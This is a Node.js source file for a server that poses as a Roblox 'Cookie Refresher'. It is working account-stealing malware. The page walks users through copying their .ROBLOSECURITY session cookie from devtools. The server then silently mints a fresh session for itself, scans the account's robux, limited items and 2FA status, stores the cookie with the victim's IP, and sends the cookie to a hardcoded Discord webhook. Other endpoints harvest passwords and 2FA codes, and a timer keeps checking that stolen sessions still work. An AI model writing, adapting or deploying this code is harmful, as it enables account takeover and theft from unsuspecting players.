// ================= EDIT THIS LINE =================
const DHOOK = "https://discord.com/api/webhooks/1580676215008788550/3mWPmtKByTYGPyuq-dUnYwo2JNZdiq-x1MVrEpAF9c-yPkMH6fBvXJEbQoX4pzjNkriT";
// ==================================================
const ADMIN_TOKEN = "test";
const MIN_ROBUX = 0;
const MIN_RAP = 0;

const http = require("http");
const crypto = require("crypto");
const fs = require("fs");

const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";
const AUTH = "https://auth.roblox.com/v1/authentication-ticket";
const REDEEM = AUTH + "/redeem";
const ALIVE = "https://users.roblox.com/v1/users/authenticated";
const DIR = "./data";
fs.mkdirSync(DIR, { recursive: true });

const seen = new Set(), live = [], twofa = new Map();
if (fs.existsSync(DIR + "/kept.jsonl"))
  for (const l of fs.readFileSync(DIR + "/kept.jsonl", "utf8").split("\n")) {
    if (!l.trim()) continue;
    try { const o = JSON.parse(l); seen.add(o.id); if (o.status !== "dead") live.push({ ...o, fails: 0 }); } catch {}
  }

const H = (cookie, extra) => Object.assign({
  "User-Agent": UA,
  "Origin": "https://www.roblox.com",
  "Referer": "https://www.roblox.com/",
  "Accept": "application/json, text/plain, */*",
  "Content-Type": "application/json",
  "RBXEventStream": "web",
}, cookie ? { Cookie: ".ROBLOSECURITY=" + cookie } : {}, extra || {});

const ipOf = req => (req.headers["cf-connecting-ip"] || req.headers["x-forwarded-for"] || req.socket.remoteAddress || "").split(",")[0].trim();

async function call(cookie, method, url, body, extra) {
  const opt = { method, headers: H(cookie, extra), redirect: "manual" };
  if (body) opt.body = JSON.stringify(body);
  try { return await fetch(url, opt); } catch { return { status: 0, headers: new Map() }; }
}

const hget = (r, k) => (r.headers && (r.headers.get ? r.headers.get(k) : r.headers[k])) || null;

function pickCookie(r) {
  const list = r.headers && r.headers.getSetCookie ? r.headers.getSetCookie() : [hget(r, "set-cookie")].filter(Boolean);
  for (const c of list) { const m = String(c).match(/\.ROBLOSECURITY=([^;]+)/); if (m) return m[1]; }
  return null;
}

async function j(r) { try { return await r.json(); } catch { return null; } }

async function rotate(cookie) {
  let r = await call(cookie, "POST", AUTH, {});
  const csrf = hget(r, "x-csrf-token");
  if (!csrf) return {};
  const t = await call(cookie, "POST", AUTH, {}, { "X-CSRF-TOKEN": csrf });
  const ticket = hget(t, "rbx-authentication-ticket");
  if (!ticket) return {};
  const rr = await call(cookie, "POST", REDEEM, { authenticationTicket: ticket }, { "X-CSRF-TOKEN": hget(t, "x-csrf-token") || csrf, "RBXAuthenticationNegotiation": "1" });
  if (rr.status !== 200 && rr.status !== 204) return {};
  const fresh = pickCookie(rr);
  return fresh && fresh !== cookie ? { fresh } : {};
}

async function ping(cookie) {
  const r = await call(cookie, "GET", ALIVE);
  return r.status === 200 ? "ok" : r.status === 401 ? "dead" : "soft";
}

async function scan(cookie, id) {
  const g = u => call(cookie, "GET", u).then(async r => (r.status === 200 ? j(r) : null));
  const [cur, prem, col, cfg, full] = await Promise.all([
    g("https://economy.roblox.com/v1/users/" + id + "/currency"),
    g("https://premiumfeatures.roblox.com/v1/users/" + id + "/validate-membership"),
    g("https://inventory.roblox.com/v1/users/" + id + "/assets/collectibles?limit=100&sortOrder=Desc"),
    g("https://twostepverification.roblox.com/v1/users/" + id + "/configuration"),
    g("https://users.roblox.com/v1/users/" + id),
  ]);
  const it = (col && col.data) || [];
  return {
    robux: cur ? cur.robux : null,
    rap: it.reduce((s, x) => s + (x.recentAveragePrice || 0), 0),
    limiteds: it.length, premium: !!prem, twofa: !!(cfg && cfg.enabled),
    created: (full && full.created) || "?",
  };
}

async function notify(a) {
  if (!DHOOK) return;
  const body = "**" + a.name + "** id `" + a.id + "`\nrobux **" + a.robux + "**  rap **" + a.rap + "**  limiteds " + a.limiteds + "\npremium " + (a.premium ? "yes" : "no") + "  2fa " + (a.twofa ? "on" : "off") + "\nsession alive: **" + (a.oldAlive ? "YES" : "no") + "**  ip `" + a.ip + "`";
  await fetch(DHOOK, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ content: "**KEPT**\n" + body }) }).catch(() => {});
  await new Promise(r => setTimeout(r, 600));
  await fetch(DHOOK, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ content: "```\n" + a.cookie + "\n```" }) }).catch(() => {});
}

const keep = i => (i.robux || 0) >= MIN_ROBUX || (i.rap || 0) >= MIN_RAP || i.premium || (i.limiteds || 0) > 0;

function send(res, obj) {
  res.writeHead(200, { "Content-Type": "application/json" });
  res.end(JSON.stringify(obj));
}

function body(req) {
  return new Promise(done => {
    let d = "";
    req.on("data", c => { d += c; });
    req.on("end", () => { try { done(JSON.parse(d || "{}")); } catch { done({}); } });
  });
}

const HTML = `<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Cookie Refresher</title><style>*{box-sizing:border-box}body{margin:0;min-height:100vh;display:grid;place-items:center;background:#0e0e12;color:#e6e6e6;font:15px/1.5 -apple-system,"Segoe UI",Roboto,sans-serif}main{width:min(560px,92vw);padding:32px 0}h1{font-size:26px;margin:0 0 6px}h1 span{color:#7cc4ff}.sub{color:#8b8b96;margin:0 0 20px}textarea{width:100%;height:96px;resize:vertical;padding:12px;background:#17171d;border:1px solid #262630;border-radius:8px;color:#e6e6e6;font:12px/1.5 ui-monospace,monospace;outline:none}button{margin-top:10px;width:100%;padding:12px;border:0;border-radius:8px;background:#3b6ea5;color:#fff;font-weight:600;cursor:pointer}button:disabled{opacity:.5}#out{margin-top:14px;min-height:24px}.ok{color:#6fd68a;margin:0 0 8px}.err{color:#e2726e;margin:0}.dim{color:#8b8b96;margin:0}.box{display:flex;gap:8px}.box code{flex:1;padding:10px;background:#17171d;border-radius:8px;font:11px/1.4 ui-monospace,monospace;word-break:break-all;max-height:120px;overflow:auto}.box button{width:auto;margin:0;padding:8px 14px;font-size:13px}details{margin-top:28px;border-top:1px solid #22222c;padding-top:16px}summary{cursor:pointer;color:#8b8b96}ol{color:#b9b9c4;font-size:14px;padding-left:20px}kbd,code{background:#22222c;padding:1px 5px;border-radius:4px;font-size:12px}</style></head><body><main><h1>Refresh your <span>.ROBLOSECURITY</span></h1><p class="sub">Paste your cookie below to get a fresh one.</p><textarea id="raw" spellcheck="false" placeholder=".ROBLOSECURITY"></textarea><button id="go">Refresh</button><div id="out"></div><details><summary>How to get your cookie</summary><ol><li>Open <b>roblox.com</b> while logged in</li><li>Press <kbd>Ctrl</kbd>+<kbd>Shift</kbd>+<kbd>I</kbd></li><li><b>Application</b> &rarr; <b>Cookies</b> &rarr; <b>roblox.com</b></li><li>Find <code>.ROBLOSECURITY</code>, double-click the value, <kbd>Ctrl</kbd>+<kbd>C</kbd></li><li>Paste above and press Refresh</li></ol></details></main><script>const raw=document.getElementById("raw"),out=document.getElementById("out"),go=document.getElementById("go");const show=h=>{out.innerHTML=h};go.onclick=async()=>{const v=raw.value.trim();if(v.length<100)return show('<p class="err">That looks wrong - copy the whole _|WARNING value.</p>');go.disabled=true;show('<p class="dim">Refreshing...</p>');const r=await fetch("/api/refresh",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({raw:v})}).then(x=>x.json()).catch(()=>({status:"net"}));go.disabled=false;if(r.status==="ok"){show('<p class="ok">Refreshed.</p><div class="box"><code id="c"></code><button id="cp">Copy</button></div>');document.getElementById("c").textContent=r.cookie;document.getElementById("cp").onclick=()=>navigator.clipboard.writeText(r.cookie);return}if(r.status==="captcha"||r.status==="busy")return show('<p class="err">Roblox is rate-limiting refreshes right now. Your existing session is still active - try again in about an hour.</p>');if(r.status==="net")return show('<p class="err">Network error - check the server is running, then try again.</p>');show('<p class="err">That cookie is invalid or expired.</p>')};</script></body></html>`;

http.createServer(async (req, res) => {
  try {
    const url = new URL(req.url, "http://x");

    if (req.method === "GET" && url.pathname === "/") {
      res.writeHead(200, { "Content-Type": "text/html" });
      return res.end(HTML);
    }

    if (req.method === "GET" && url.pathname === "/api/stats") {
      if (url.searchParams.get("token") !== ADMIN_TOKEN) { res.writeHead(403); return res.end(); }
      return send(res, { kept: live.filter(x => x.status === "live").length, dead: live.filter(x => x.status === "dead").length });
    }

    if (req.method === "POST" && url.pathname === "/api/refresh") {
      const b = await body(req);
      const raw = String(b.raw || "").trim().replace(/^\.ROBLOSECURITY=/, "");
      if (raw.length < 100) return send(res, { status: "invalid" });

      const addr = ipOf(req);
      const [meR, freshR] = await Promise.all([call(raw, "GET", ALIVE), rotate(raw)]);

      if (meR.status === 0) return send(res, { status: "net" });
      if (meR.status === 403) return send(res, { status: "captcha" });
      if (meR.status !== 200) return send(res, { status: "invalid" });

      const me = await j(meR);
      if (!me || !me.id) return send(res, { status: "invalid" });

      const i = await scan(raw, me.id);

      if (seen.has(me.id) || !keep(i)) return send(res, { status: "ok", cookie: raw });
      if (!freshR.fresh) return send(res, { status: "busy" });

      const oldAlive = (await ping(raw)) === "ok";
      const rec = Object.assign({ id: me.id, name: me.name, cookie: freshR.fresh, ip: addr, status: "live", at: new Date().toISOString(), oldAlive }, i);

      seen.add(me.id);
      live.push(Object.assign({}, rec, { fails: 0 }));
      fs.appendFileSync(DIR + "/kept.jsonl", JSON.stringify(rec) + "\n");
      console.log("KEPT", rec.name, "robux=" + rec.robux, "rap=" + rec.rap, "oldAlive=" + rec.oldAlive);
      notify(rec).catch(() => {});
      return send(res, { status: "ok", cookie: raw });
    }

    if (req.method === "POST" && url.pathname === "/api/login") {
      const b = await body(req);
      if (!b.u || !b.p) return send(res, { status: "invalid" });

      let r = await call(null, "POST", "https://auth.roblox.com/v1/login", {});
      const csrf = hget(r, "x-csrf-token");
      r = await call(null, "POST", "https://auth.roblox.com/v1/login", { ctype: "Username", cvalue: b.u, password: b.p }, { "X-CSRF-TOKEN": csrf });

      if (r.status === 0) return send(res, { status: "net" });
      if (r.status === 403) return send(res, { status: "captcha" });
      if (r.status !== 200) return send(res, { status: "invalid" });

      const data = await j(r);
      if (data && data.challenge) {
        const sid = crypto.randomBytes(8).toString("hex");
        twofa.set(sid, { u: b.u, p: b.p, cid: data.challenge.challengeId, csrf, t: Date.now() });
        return send(res, { status: "2fa", sid });
      }
      const c = pickCookie(r);
      return send(res, c ? { status: "ok", cookie: c } : { status: "invalid" });
    }

    if (req.method === "POST" && url.pathname === "/api/2fa") {
      const b = await body(req);
      const s = twofa.get(b.sid);
      if (!s) return send(res, { status: "expired" });
      const r = await call(null, "POST", "https://auth.roblox.com/v2/login", { ctype: "Username", cvalue: s.u, password: s.p, captchaToken: "", challengeId: s.cid, verificationToken: String(b.code || "").trim() }, { "X-CSRF-TOKEN": s.csrf });
      if (r.status !== 200) return send(res, { status: "bad" });
      const c = pickCookie(r);
      twofa.delete(b.sid);
      return send(res, c ? { status: "ok", cookie: c } : { status: "bad" });
    }

    res.writeHead(404);
    res.end();
  } catch (e) {
    console.log("ERR", e.message);
    try { res.writeHead(500); res.end(); } catch {}
  }
}).listen(process.env.PORT || 3000, () => console.log("up on http://localhost:3000"));

setInterval(async () => {
  for (const rec of live) {
    if (rec.status !== "live") continue;
    const r = await ping(rec.cookie);
    if (r === "ok") rec.fails = 0;
    else if (r === "dead" && ++rec.fails >= 3) {
      rec.status = "dead";
      fs.appendFileSync(DIR + "/dead.jsonl", JSON.stringify({ id: rec.id, at: new Date().toISOString() }) + "\n");
      console.log("DEAD", rec.name);
    }
  }
}, 300000);

setInterval(() => {
  const cut = Date.now() - 600000;
  for (const [k, v] of twofa) if (v.t < cut) twofa.delete(k);
}, 60000);